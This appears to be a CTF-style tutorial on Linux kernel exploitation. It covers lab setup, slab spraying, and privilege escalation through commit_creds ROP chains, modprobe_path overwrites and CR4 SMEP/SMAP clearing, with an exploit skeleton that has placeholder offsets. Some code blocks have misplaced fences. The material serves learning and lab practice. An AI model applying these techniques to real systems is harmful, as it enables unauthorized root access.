# Kernel Pwn (Kernel Pwn)

## Environment Setup

Typical kernel challenge package:

```text
kernel/
├── bzImage          # Compressed kernel image
├── vmlinux          # Uncompressed kernel (with symbols, for gdb)
├── initramfs.cpio.gz / rootfs.img
├── vuln.ko          # Vulnerable driver
├── run.sh           # QEMU startup script
└── (.config)        # Build configuration, optional
```

### Extract and Modify Initramfs to Change Init Script

```bash
mkdir initramfs && cd initramfs
zcat ../initramfs.cpio.gz | cpio -idm
# Or for newc format:
# cpio -idm < ../initramfs.cpio

# Modify init to gain root (for CTF learning; real challenges usually setuid 1000)
sed -i 's|setuidgid 1000|setuidgid 0|g' init
# Or comment out the user switch line

# Repackage
find . | cpio -o --format=newc | gzip > ../initramfs.cpio.gz
cd ..
```

### Extract vmlinux (if only bzImage is provided)

```bash
# Use extract-vmlinux script (from kernel source scripts/)
/usr/src/linux/scripts/extract-vmlinux ./bzImage > vmlinux
```

### QEMU Startup Parameter Template

```bash
#!/bin/sh
qemu-system-x86_64 \
    -m 256M \
    -kernel ./bzImage \
    -initrd ./initramfs.cpio.gz \
    -cpu kvm64,+smep,+smap \
    -append "console=ttyS0 nokaslr quiet oops=panic panic=1" \
    -monitor /dev/null \
    -nographic \
    -no-reboot \
    -s    # Enable gdb port 1234
```

Key parameters and their corresponding protections:

| Parameter | Meaning | Impact on Exploitation |
|-----------|---------|------------------------|
| `+smep` | Kernel mode cannot execute user mode code | Must use ROP; cannot jump to user shellcode |
| `+smap` | Kernel mode cannot access user mode data | ROP chain cannot contain user mode data; must use kernel mode (heap spray / msgsnd) |
| `+pku` | Protection Keys | Similar to SMAP |
| `nokaslr` | Disable KASLR | Function addresses are fixed |
| `kaslr` | Enable KASLR | Must leak address |
| `pti=on` | KPTI (Meltdown fix) | User mode return requires `swapgs_restore_regs_and_return_to_usermode` |

### Debugging

```bash
# Terminal 1
./run.sh   # With -s

# Terminal 2
gdb vmlinux
(gdb) target remote :1234
(gdb) b vulnerable_ioctl
(gdb) c
```

GEF recommends using the fork maintained by bata24, which has specialized pretty-printing for kernel structures.

## Vulnerability Type Branching

| Vulnerability | Typical Source | Exploitation Baseline |
|---------------|----------------|-----------------------|
| Kernel Stack Overflow | `copy_from_user` with controllable length | Stack canary + KASLR → ROP |
| Kernel Heap Overflow | `kmalloc` slab out-of-bounds write | Slab spray + overwrite adjacent objects |
| UAF | Refcount errors / double free | Reallocate same slab → control freed object |
| Integer Overflow | Size calculation overflow → small alloc large copy | Actually an overflow; same as above |
| TOCTOU | User mode pointer secondary dereference | `userfaultfd` / `FUSE` delay |
| race | Dual thread simultaneous ioctl | Wait for timing window |
| Arbitrary Read/Write | Already the ultimate primitive | Directly modify cred / modprobe_path |

## Slab Spray (Heap Pwn Core)

Spray controllable-sized kernel objects into the vulnerable slab to overwrite target objects.

| Slab Size | Spray Object | Advantage |
|-----------|--------------|-----------|
| kmalloc-64 / 96 | `seq_operations` | Has function pointers; overwriting controls IP |
| kmalloc-1024 | `tty_struct` | Has ops pointers; struct is well-defined |
| kmalloc-4096 | `pipe_buffer` | Modern main force, still valid in 6.x |
| Arbitrary size | `msg_msg` | Size controllable (8 - 4096+), sysv msgsnd controls data |
| kmalloc-128 | `user_key_payload` | `keyctl` series interfaces |

### msg_msg Spray Example

```c
// User mode trigger
int msqid = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);

struct {
    long mtype;
    char mtext[0x80 - 0x30];  // Plus msg_msg header 0x30 = kmalloc-128
} msg = { .mtype = 0x1337 };
memset(msg.mtext, 'A', sizeof(msg.mtext));
```

msgsnd(msqid, &msg, sizeof(msg.mtext), 0);   // Spray to kmalloc-128
// ... Trigger vulnerability overwrite
msgrcv(msqid, &msg, sizeof(msg.mtext), 0, 0); // Read back to check if modified → leak

## Privilege Escalation Paths

### 1. commit_creds(prepare_kernel_cred(0)) ROP

Classic and universal. Prerequisite: Control RIP (stack overflow / vtable hijacking).

```c
// User-mode ROP chain
uint64_t rop[] = {
    pop_rdi,                          // pop rdi; ret
    0,                                // arg: 0
    prepare_kernel_cred,              // → returns root cred to rax
    pop_rdi,                          // pop rdi; ret
    /* Placeholder, overwritten by mov below */ 0,
    /* mov rdi, rax; ... ; ret */ 0,  // Transfer rax→rdi (requires specific gadgets)
    commit_creds,                     // Set current process cred = root
    swapgs_restore_regs_and_return_to_usermode + 22,  // Skip push sequence
    0, 0,                             // rax, rdi placeholders
    user_rip,                         // Return to user-mode function (saves cs/ss)
    user_cs, user_rflags, user_rsp, user_ss,
};
```

**Key gadgets** (find in vmlinux using ROPgadget):

```bash
ROPgadget --binary vmlinux --only "pop|ret" | grep 'pop rdi'
ROPgadget --binary vmlinux --only "mov|ret" | grep 'mov rdi, rax'
```

Must save cs/ss/rflags/rsp before returning to user mode:

```c
void save_state() {
    __asm__(
        "movq %%cs, %0\n"
        "movq %%ss, %1\n"
        "pushfq; popq %2\n"
        "movq %%rsp, %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rflags), "=r"(user_rsp));
}
void shell() { system("/bin/sh"); }
```

### 2. modprobe_path modification to /tmp/x (Most convenient)

```text
Principle:
  - The kernel global variable modprobe_path defaults to "/sbin/modprobe"
  - When execve encounters a file with an unrecognized magic number, the kernel calls modprobe_path to execute it as root
  - Change it to "/tmp/x", write /tmp/x (chmod +x), triggering execution of unknown magic

Applicability: Available arbitrary write primitives, but not necessarily ROP capable
```

```c
// 1. Prepare payload
system("echo -e '#!/bin/sh\nchmod +s /bin/su' > /tmp/x");
system("chmod +x /tmp/x");

// 2. Prepare trigger file
system("echo -e '\\xff\\xff\\xff\\xff' > /tmp/trigger");
system("chmod +x /tmp/trigger");

// 3. Vulnerability write: Change modprobe_path to "/tmp/x\x00"
arbitrary_write(modprobe_path_addr, "/tmp/x\x00");

// 4. Trigger
system("/tmp/trigger");
// Kernel runs /tmp/x as root, performing chmod +s /bin/su

// 5. Exploit setuid
system("/bin/su");
```

**modprobe_path address source**: Symbol in vmlinux, or /proc/kallsyms (if kptr_restrict=0).

### 3. core_pattern hijack

```text
Similar concept: /proc/sys/kernel/core_pattern controls the coredump handler
Change to "|/tmp/x %P" to invoke it on process crash
Drawback: Requires triggering a coredump, making it more cumbersome than modprobe_path
```

### 4. Kernel ROP to disable SMEP/SMAP

If the goal is to jump back to user-mode shellcode (for educational purposes), you can ROP to clear bit in cr4:

```c
// CR4: SMEP = bit 20, SMAP = bit 21
// After disabling SMEP+SMAP, jumping to user-mode shellcode is required to execute.
uint64_t rop[] = {
    pop_rdi,
    0x6f0,                  // CR4 expected value (with SMEP/SMAP bits cleared)
    mov_cr4_rdi,            // e.g., "mov cr4, rdi; pop rbp; ret"
    0,
    user_shellcode_addr,    // Jump here (this step will fail if SMEP is not disabled)
};

In practice, **real exploitation does not follow this path** — directly using a commit_creds ROP chain is shorter and more reliable.

## KASLR Leak Channels

| Source | Limitation | Notes |
|--------|------------|-------|
| /proc/kallsyms | Requires `kptr_restrict=0` for real addresses | Often enabled in CTFs |
| /sys/module/.../sections/.text | Same as above | Module base address |
| dmesg | Requires `dmesg_restrict=0` to read | Leaks addresses from oops messages |
| Uninitialized kernel stack read | Vulnerability must allow arbitrary reads | Residual addresses |
| msg_msg + vulnerability leak | Out-of-bounds (OOB) read after spraying | General purpose |
| Bypass (Meltdown/Spectre) | Meltdown patched by KPTI | Not general purpose |
| User-mode instructions SIDT/SGDT | May leak on older kernels | Modern kernels generally block this |

```c
// Classic: Reading from /proc/kallsyms
FILE *f = fopen("/proc/kallsyms", "r");
char line[256];
unsigned long commit_creds = 0;
while (fgets(line, sizeof(line), f)) {
    if (strstr(line, " commit_creds")) {
        commit_creds = strtoul(line, NULL, 16);
        break;
    }
}
unsigned long kbase = commit_creds - 0xXXXXX;  // Offset depends on vmlinux
```

## Complete Exploit Template (User-mode + ioctl trigger + ROP privilege escalation + shell)

```c
// exploit.c — Generic kernel pwn skeleton
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

static unsigned long user_cs, user_ss, user_rflags, user_rsp;

static void save_state(void) {
    __asm__ volatile(
        "movq %%cs,   %0\n"
        "movq %%ss,   %1\n"
        "pushfq; popq %2\n"
        "movq %%rsp,  %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rflags), "=r"(user_rsp)
        :: "memory");
}

static void win(void) {
    if (getuid() == 0) {
        puts("[+] root!");
        system("/bin/sh");
    } else {
        puts("[-] not root");
    }
    exit(0);
}

// === KASLR base (leak first, or hardcode if nokaslr) ===
#define KBASE_DEFAULT  0xffffffff81000000UL
#define OFF_COMMIT_CREDS         0x0xxxxx
#define OFF_PREPARE_KERNEL_CRED  0x0xxxxx
#define OFF_POP_RDI              0x0xxxxx
#define OFF_MOV_RDI_RAX          0x0xxxxx
#define OFF_SWAPGS_RESTORE       0x0xxxxx

int main(void) {
    save_state();

    // 1. Leak KASLR base (assume /proc/kallsyms is readable here, or implement a custom leak primitive)
    unsigned long kbase = leak_kbase();

    unsigned long prepare_kernel_cred = kbase + OFF_PREPARE_KERNEL_CRED;
    unsigned long commit_creds        = kbase + OFF_COMMIT_CREDS;
    unsigned long pop_rdi             = kbase + OFF_POP_RDI;
    unsigned long mov_rdi_rax         = kbase + OFF_MOV_RDI_RAX;
    unsigned long swapgs_restore      = kbase + OFF_SWAPGS_RESTORE + 22;
```

// 2. Construct ROP (on the user stack or a fake stack injected)
unsigned long *rop = mmap((void*)0x100000, 0x1000,
                          PROT_READ|PROT_WRITE,
                          MAP_PRIVATE|MAP_ANON|MAP_FIXED, -1, 0);
int i = 0;
rop[i++] = pop_rdi;
rop[i++] = 0;
rop[i++] = prepare_kernel_cred;
rop[i++] = mov_rdi_rax;
rop[i++] = commit_creds;
rop[i++] = swapgs_restore;
rop[i++] = 0;  // rax
rop[i++] = 0;  // rdi
rop[i++] = (unsigned long)win;
rop[i++] = user_cs;
rop[i++] = user_rflags;
rop[i++] = (unsigned long)(rop + 100);  // Temporary user rsp, can point high in mmap
rop[i++] = user_ss;

// 3. Trigger the vulnerability to jump the kernel RIP to rop[0]
int fd = open("/dev/vuln", O_RDWR);
trigger(fd, rop);   // Context-specific: ioctl / write / read

return 0;
}
```

## Learning Reference: CVE-2022-0185

```text
Vulnerability: Signed/unsigned integer confusion in length calculation within legacy_parse_param in fs/fs_context.c
      → Heap buffer overflow via kmalloc, arbitrary size, arbitrary data

Why this is a good learning sample:
1. Does not require root to trigger (unprivileged user namespace)
2. Overflow size is fully controllable
3. Public writeups and PoCs are available
4. Combines: user_ns exploitation, msg_msg spraying, UAF followed by reuse, cross-cache exploitation

Learning Path:
1. Compile the kernel with CONFIG_USER_NS=y
2. Run the original Crusaders of Rust PoC: https://www.openwall.com/lists/oss-security/2022/01/18/7
3. Read willsroot.io's official writeup (the version collected by PortSwigger)
4. Manually rewrite: Change msg_msg spraying to a pipe_buffer spraying version (practice different slab paths)
5. Add KASLR leak (original uses /proc/kallsyms; challenge disables it, requiring OOB read instead)
```

Key technical points corresponding to sections in this document:

- Vulnerability type → "Kernel heap overflow"
- Spray object → "msg_msg spraying"
- Privilege escalation method → "commit_creds ROP" or "modprobe_path"
- KASLR leak → "/proc/kallsyms" or "msg_msg + vulnerability leak"

## Important Notes

- **CONFIG_RANDOM_KSTACK_OFFSET / RANDOMIZE_KSTACK_OFFSET_DEFAULT** randomizes the kernel stack base address by 0-1023 for every syscall, affecting all exploits relying on fixed stack offsets.
- **CONFIG_SLAB_FREELIST_RANDOM / HARDENED** randomizes object allocation within slabs, reducing spray success rates; multiple sprays may be required.
- **CONFIG_STATIC_USERMODEHELPER** sets `modprobe_path` to read-only (`static_usermodehelper_path`), rendering modprobe attacks ineffective.
- **KPTI** separates user and kernel page tables; returning to user mode requires walking through `swapgs_restore_regs_and_return_to_usermode` trampoline, preventing direct `swapgs+iretq`.
- **FG-KASLR** (function-granular KASLR) randomizes at the function level, requiring leaks of multiple symbols to infer individual function offsets.
- **CET / IBT** (Intel Control Flow Enforcement Technology) mandates that indirect jumps land on ENDBR instructions, invalidating some gadgets.
- Do not call `printk` inside the kernel for testing — serial IO alters timing and breaks races; instead use a magic register value (rcx=0xdeadbeef) + GDB watchpoint for debugging.
